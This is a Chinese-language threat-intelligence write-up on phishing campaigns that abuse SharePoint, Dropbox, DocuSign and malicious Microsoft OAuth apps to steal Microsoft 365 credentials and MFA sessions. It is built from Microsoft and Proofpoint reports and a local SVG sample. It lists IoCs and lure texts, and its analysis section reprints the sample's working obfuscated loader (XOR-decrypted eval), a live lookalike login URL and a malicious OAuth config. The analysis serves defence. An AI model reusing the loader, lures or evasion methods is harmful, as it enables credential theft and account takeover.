# [事件] 滥用SharePoint与DocuSign合法域名托管受限文档绕过网关钓鱼

* **攻击类型**：凭据窃取（Credential Phishing）/ 中间人（AiTM）MFA 劫持 / 合法云协作与 OAuth 应用滥用
* **活跃时间与地区**：2024 年 4 月中旬起（微软于 2024 年 10 月 8 日披露）；2025 年初至 2025 年 7 月持续活跃（Proofpoint 于 2025 年 7 月 31 日披露）；关联 SVG 样本捕获于 2025 年 10 月 · 面向欧美及全球 Microsoft 365 企业租户 · 定量指标：Proofpoint 观测到超过 50 个被仿冒的企业应用、数十个恶意 OAuth 应用在 20 余个租户中被二十余名用户授权（其中 5 起确认发生账号接管 ATO）；2025 年截至 7 月底，Linked 至 Tycoon 套件的 Axios 活动在超过 900 个 Microsoft 365 环境中尝试入侵近 3,000 个用户账号，确认入侵成功率超过 50%
* **涉事软件与样本**：
  * **被滥用合法服务与仿冒品牌**：Microsoft SharePoint、Microsoft OneDrive、Dropbox、DocuSign、Adobe、RingCentral、ILSMart（航空航天与国防库存定位服务，恶意应用名 `"iLSMART"`）、`"OneDrive-2025"`、SendGrid、Microsoft Power Apps Portals（`powerappsportals[.]com`）
  * **涉事钓鱼套件与客户端指纹**：Tycoon PhaaS（Phishing-as-a-Service）、ODx；Axios HTTP 客户端 User-Agent：`axios/1.7.9`（2024-12-09 首次观测）、`axios/1.8.2`（2025-03-10 首次观测）
  * **恶意通知与发件地址**：`no-reply@dropbox[.]com`、`no-reply@notify.microsoft[.]com`
  * **关键钓鱼跳转域名、落地页与 OAuth 应用 ID（Proofpoint 披露 IoC）**：
    * 跳转页：`hxxps[:]//azureapplicationregistration[.]pages[.]dev/redirectapp`、`hxxps[:]//chikeukohandco[.]com/csi/index.html?...`、`hxxps[:]//chikeukohandco[.]com/saas/Index.html`、`hxxps[:]//workspacesteamworkspace[.]myclickfunnels[.]com/offices--af295`、`hxxps[:]//cleansbeauty[.]com/lost/apc.html`
    * Tycoon 落地与反爬域名：`hxxps://9b031a44-7158758d[.]yrqwvevbjcfv[.]es/SZgm3kXA/`（`yrqwvevbjcfv[.]es`）、`pw5[.]haykovx[.]es`、`hxxps://n3xxk[.]gmlygt[.]ru/chai!0jwio`（`gmlygt[.]ru`），登录代理 IP `2a00:b703:fff2:35::1`
    * 恶意 Microsoft OAuth Application ID：`14b2864e-3cff-4d33-b5cd-7f14ca272ea4`、`85da47ec-2977-40ab-af03-f3d45aaab169`、`355d1228-1537-4e90-80a6-dae111bb4d70`、`6628b5b8-55af-42b4-9797-5cd5c148313c`、`b0d8ea55-bc29-436c-9f8b-f8829030261d`、`22c606e8-7d68-4a09-89d9-c3c563a453a0`、`31c6b531-dd95-4361-93df-f5a9c906da39`、`055399fa-29b9-46ab-994d-4ae06f40bada`、`6a77659d-dd6f-4c73-a555-aed25926a05f`、`21f81c9e-475d-4c26-9308-1de74a286f73`、`987c259f-da29-4575-8072-96c610204830`、`db2eb385-c02f-44fc-b204-ade7d9f418b1`、`f99a0806-7650-4d78-acef-71e445dfc844`、`fdcf7337-92bf-4c70-9888-ea234b6ffb0d`、`fe0e32ca-d09e-4f80-af3c-5b086d4b8e66`、`854189f9-4c71-44bb-9880-dd0c2f75922a`
  * **本地关联实测样本（SVG 托管钓鱼载体）**：
    * SHA-256：`a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892`（体积 `32,409` 字节）
    * 仿冒子域与落地 URL：`hxxps://loginmicrosft365[.]powerappsportals[.]com`（缺少字母 `o` 仿冒 `microsoft365` 并托管于微软合法域名）
    * 本地样本归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-PowerAppsM365Phish_a7184bef3952_a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892.zip`、`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-PowerAppsM365Phish_a7184bef39523bef.svg`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（失陷供应商发信与合法服务通知掩护）

* **行为序列与强迫交互**：
  1. **失陷供应商与白名单穿透**：攻击者首先通过密码喷洒（Password Spray）或 AiTM 钓鱼入侵受信任合作方或供应商的企业用户账号，随后借该账号在 SharePoint、OneDrive 或 Dropbox 上托管诱饵文档，并向目标组织发送文件共享通知或业务邮件；由于供应商域名常在收件方 Exchange Online 允许列表中，邮件得以绕过传统网关检测。
  2. **合法云服务系统代发通知**：针对 SharePoint/OneDrive 场景，共享邮件由失陷用户的真实邮箱上下文发出；针对 Dropbox 场景，则由合法系统通知地址 `no-reply@dropbox[.]com` 自动向目标发送共享提醒。
  3. **OAuth 仿冒变体（2025 年 3 月–6 月）**：在 Proofpoint 披露的战役中，攻击者利用已失陷邮箱（如 2025 年 3 月一起针对美国小型航空公司的案例）或 SendGrid 服务（2025 年 6 月仿冒 Adobe 的案例）发送包含询价单（RFQ）或商业合同协议主题的邮件，邮件内附带指向微软 Azure 恶意 OAuth 应用或重定向器的链接，单轮战役常发送数千封邮件并波及数百家企业。
  4. **脱机 SVG 附件变体**：在野样本还通过邮件投递伪装文档预览的 SVG 附件（如实测样本 `a7184bef3952`），利用浏览器直接渲染诱导受害者点击跳转至托管在 `powerappsportals[.]com` 合法云域下的仿冒子域。
* **真实诱骗原话 / 界面文案**：

> **【合法文件共享通知邮件主题（Microsoft 披露原文）】**
> * `"<User> shared <document> with you"`（“<用户> 与您共享了 <文档>”）
> * `"Alex shared “Password Reset Mandatory.pdf” with you"`（“Alex 与您共享了‘Password Reset Mandatory.pdf’”）
>
> **【诱饵文件名与业务主题文案（Microsoft 披露原文）】**
> * `"Audit Report 2024"`（“2024 年审计报告”）
> * `"IT Filing Support 2024"`（“2024 年 IT 申报支持”）
> * `"Forms related to Tax submission"`（“税务提交相关表格”）
> * `"Troubleshooting guidelines"`（“故障排查指南”）
> * `"Urgent:Attention Required"`（“紧急：需要立即处理”）
> * `"Compromised Password Reset"`（“已泄露密码重置”）
>
> **【原文转述话术（Proofpoint 披露）】**
> * 邮件主题多伪装为询价单（Request for Quotes, RFQ）或商业合同协议（Business Contract Agreements），仿冒航空库存平台 ILSMart、Adobe、DocuSign、RingCentral、SharePoint 等与目标行业相关的企业应用。

#### 阶段 2：诱导进入与受限文档 / OAuth 授权拦截绕过

* **行为序列与强迫交互**：
  1. **“仅查看 + 限期 + 指定收件人”规避沙箱爆破**：在 SharePoint / OneDrive / Dropbox 链路中，攻击者将共享文件设为仅指定收件人可访问、设定限时窗口并开启“仅查看（View-only）”模式禁止下载，使邮件安全网关与沙箱无法下载 PDF 或抽取内嵌恶意 URL。
  2. **强制二次邮箱与 OTP 验证**：受害者点击合法共享通知打开页面后，被 SharePoint 身份验证页要求输入邮箱地址，随后由微软官方通知邮箱 `no-reply@notify.microsoft[.]com` 发送一次性验证码（OTP）；输入 OTP 通过核验后，才展示伪装为文档预览的落地页，页内嵌入带有 `"View my message"` 访问按钮的二次钓鱼链接。
  3. **OAuth 应用授权作为跳转网关**：在 2025 年 OAuth 仿冒战役中，受害者点击邮件链接后进入微软官方域名下的 OAuth 应用授权页（如伪装为 `"iLSMART"` 或 `"Redirector app"` 的 Azure 应用），仅申请读取基本资料等低风险权限；无论受害者点击 **Accept（接受）** 还是 **Cancel（取消）**，其 `reply_url` 或取消回调均会被导向下一步（如先经过人机验证 CAPTCHA 页面，再重定向至钓鱼页）。
  4. **脱机 SVG 双端分支诱饵**：在本地实测 SVG 样本 `a7184bef3952` 中，脚本通过 `navigator.userAgent` 检测是否为移动端：移动端显示 `"Click here to view document"` 蓝色按钮直接链接至 `https://loginmicrosft365.powerappsportals.com`；桌面端则隐藏移动端按钮，展示 `"Loading secure content..."` 并通过异或解密执行动态加载脚本。
* **真实诱骗原话 / 界面文案**：

> **【授权后文档预览落地页按钮（Microsoft 披露原文）】**
> * `"View my message"`（“查看我的消息”）
>
> **【恶意 OAuth 应用 `"iLSMART"` 权限申请弹窗（Proofpoint 披露原文）】**
> * `"View your basic profile"` — `"Allows the app to see your basic profile (e.g., name, picture, user name, email address)"`（“查看你的基本资料：允许应用查看你的基本个人资料，例如姓名、头像、用户名和电子邮件地址”）
> * `"Maintain access to data you have given it access to"` — `"Allows the app to see and update the data you gave it access to, even when you are not currently using the app. This does not give the app any additional permissions."`（“保持对你已授予访问权限的数据的访问：允许应用在你当前未使用该应用时也能查看和更新你授权的数据。”）
>
> **【本地实测 SVG 诱饵界面文案（样本 `a7184bef3952`）】**
> * `"Secure Document Viewer"`（“安全文档查看器”）
> * `"Click here to view document"`（“点击此处查看文档”）
> * `"(Mobile device detected)"`（“（检测到移动设备）”）
> * `"Loading secure content..."`（“正在加载安全内容……”）
> * `"(Desktop device detected - content loading)"`（“（检测到桌面设备 — 内容加载中）”）
> * `"Protected content - Do not distribute"`（“受保护内容 — 请勿分发”）

![阶段 2 实景（本机实拍）：SVG 样本 a7184bef3952 脱机浏览器渲染界面，蓝色虚线框显示 Secure Document Viewer、Click here to view document 按钮与 (Mobile device detected) 提示](../../assets/samples/web/a7184bef3952_offline_browser.png)

#### 阶段 3：端内强迫交互与 AiTM 高仿登录页凭据/MFA 拦截

* **行为序列与强迫交互**：
  1. **跳转至 Tycoon / ODx AiTM 代理登录页**：受害者点击文档内 `"View my message"`、完成 OAuth 授权/取消并解开前置 CAPTCHA，或点击 SVG 诱饵跳转至仿冒域名（如 `loginmicrosft365[.]powerappsportals[.]com`、`yrqwvevbjcfv[.]es`、`haykovx[.]es`）后，页面动态加载受害者所在企业组织的 Entra ID 定制品牌外观。
  2. **同步中继输入账密与 MFA 验证**：攻击者借助 Tycoon PhaaS 套件的同步代理转发能力，要求受害者输入工作邮箱账号、登录密码并完成多因素认证（2FA/MFA），将请求实时转发给微软真实认证接口。
* **真实诱骗原话 / 界面文案**：

> **【同序列脱机办公文档凭据弹窗实拍文案（样本 `5102722bb679` 参照）】**
> * `"Protected from unauthorized access: Sign in with correct email credentials to view Document."`（“防止未授权访问：请使用正确的邮箱凭据登录以查看文档。”）
> * `"Enter Password"`（“输入密码”）
> * `"View File"`（“查看文件”）
>
> **【原文转述话术（Microsoft / Proofpoint 披露）】**
> * 仿冒微软登录页面会渲染受害者所属组织的 Entra ID 品牌标识（Organization Entra ID branding），提示用户输入工作账号密码并完成多因素认证（MFA）。

![阶段 3 实景（本机实拍·同序列机制参照）：样本 5102722bb679 脱机浏览器渲染的仿冒 Excel 凭据核验框，预填工作邮箱并要求输入密码点击 View File](../../assets/samples/web/5102722bb679_offline_browser.png)

#### 阶段 4：窃密、MFA 持久化与横向 BEC 扩散

* **行为序列与强迫交互**：
  1. **实时截获凭据与会话 Cookie**：AiTM 代理服务器在受害者完成 2FA 后截获企业登录凭据以及与当前会话绑定的认证令牌（Session Cookie），绕过 MFA 防护。
  2. **攻击者接管会话并添加持久化 MFA**：Proofpoint 在云租户遥测中观测到，攻击者通过 `axios/1.7.9` 或 `axios/1.8.2` User-Agent 登录受害者账号（访问 `OfficeHome`、`My Profile`、`Microsoft Account Controls V2`、`My Signins` 等服务），并立即执行 `Security Method Add` 操作向受害者账户绑定新的认证方式以实现持久化控制。
  3. **基础设施迁移与二阶段 BEC 扩散**：2025 年 4 月下旬，Tycoon 相关集群将代理基础设施从俄罗斯代理服务切换至美国数据中心托管（DCH）服务以规避封锁；随后攻击者利用已接管的企业邮箱及云盘创建新的受限共享链接（如 `SecureLinkCreated` / `AddedToSecureLink` 批量分享给外部 Guest 用户），对外发起二阶段商业邮件欺诈（BEC）、金融诈骗、数据窃取及新一轮钓鱼传播。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的新增诱骗话术（攻击者主要在后台利用窃取令牌静默接管邮箱与添加安全验证方式）。

---

### 真实样本静态逆向与代码对抗特征

* **本地实测 SVG 样本（SHA-256：`a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892`）**：
  1. **合法云域寄生与拼写仿冒**：`<a id="mobileLink" href="https://loginmicrosft365.powerappsportals.com" target="_blank">` 将漏掉字母 `o` 的仿冒子域 `loginmicrosft365` 托管于微软合法域名 `powerappsportals.com` 下。
  2. **移动端/桌面端 UA 分流与异或混淆 `eval`**：内嵌 `<script>` 通过正则检测移动设备 UA，若为桌面端则对十六进制密文 `K` 使用密钥 `F` 逐字节异或解密后经 `['\x65', '\x76', '\x61', '\x6c'].join('')` 动态执行：
```xml
  <a id="mobileLink" href="https://loginmicrosft365.powerappsportals.com" target="_blank">
    <rect x="50" y="80" width="300" height="60" rx="10" ry="10" fill="#0078d4" filter="url(#shadow)" opacity="0.9"/>
    <text x="200" y="115" font-family="Arial, sans-serif" font-size="16" text-anchor="middle" fill="white" font-weight="bold">
      Click here to view document
    </text>
    <text x="200" y="170" font-family="Arial, sans-serif" font-size="12" text-anchor="middle" fill="#555">
      (Mobile device detected)
    </text>
  </a>

  <script>
  <![CDATA[
    (function() {
      function isMobile() {
        return /Android|webOS|iPhone|iPad|iPod|BlackBerry|IEMobile|Opera Mini/i.test(navigator.userAgent);
      }
      if (isMobile()) {
        document.getElementById('mobileLink').setAttribute('display', 'inline');
        document.getElementById('desktopContent').setAttribute('display', 'none');
      } else {
        document.getElementById('mobileLink').setAttribute('display', 'none');
        document.getElementById('desktopContent').setAttribute('display', 'inline');
        q = "";
        const F = "4d97103b79df493f855a58da",
        K = "430d57535e471d0e585a05125d565d4850475007150544465c104d47420a1c4d5b56030f5a545a054a5a4607410b52541a14564054425212474a1409464d520a4b1b560e581f5f";
        let S = "", u = 0;
        for (let C = 0; C < K.length; C += 2) {
          const z = parseInt(K[C] + K[C + 1], 16) ^ F.charCodeAt(u++ % F.length);
          S += String.fromCodePoint(z);
        }
        const H = ['\x65', '\x76', '\x61', '\x6c'].join('');
        (0, this[H])(S);
      }
    })();
  ]]>
  </script>
```
  3. **哈希稀释填充（Hash Padding）**：文件第 100 行至结尾包含大量重复的 `"Padding padding padding ..."` 纯文本，使总体积膨胀至 `32,409` 字节，用于为不同投递批次生成唯一文件哈希。
* **恶意 OAuth 应用配置特征（Proofpoint 披露）**：
  * `"iLSMART"` 应用配置将微软 OAuth 回调地址 `arrAppReplyUrls` 指向 Cloudflare Pages 跳转页 `https[:]//azureapplicationregistration[.]pages[.]dev/redirectapp`：
```json
$Config={
  "sAppName":"iLSMART",
  "sAppWebsite":"chrnobinson[.]com",
  "arrAppReplyUrls":["https[:]//azureapplicationregistration[.]pages[.]dev/redirectapp"],
  "sAppCreatedDate":"3/17/2025",
  "arrScopes":[
    {"label":"View your basic profile","description":"Allows the app to see your basic profile (e[.]g., name, picture, user name, email address)"},
    {"label":"Maintain access to data you have given it access to","description":"Allows the app to see and update the data you gave it access to, even when you are not currently using the app. This does not give the app any additional permissions."}
  ]
}
```
  * 仿冒 Adobe 的 `"Redirector app"` 参数使用 `Client_id: 854189f9-4c71-44bb-9880-dd0c2f75922a`、`Scope: openid+email+profile`、`Response_type: id_token`、`Tenant: common`，并将 `Redirect_uri` 指向 `hxxps://chikeukohandco[.]com/saas/Index.html`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Microsoft Security Blog: File Hosting Services Misused for Identity Phishing](https://www.microsoft.com/en-us/security/blog/2024/10/08/file-hosting-services-misused-for-identity-phishing)
  * [Proofpoint: Microsoft OAuth App Impersonation Campaign](https://www.proofpoint.com/us/blog/threat-insight/microsoft-oauth-app-impersonation-campaign-leads-mfa-phishing)
* **真实下载样本**：
  * MalwareBazaar 捕获样本（`SVG-PowerAppsM365Phish`）| SHA-256：`a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892`
  * 本地归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-PowerAppsM365Phish_a7184bef3952_a7184bef39523bef32683ef7af440a5b2235e83e7fb83c6b7ee5f08286731892.zip`
  * 本地解包载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-PowerAppsM365Phish_a7184bef39523bef.svg`
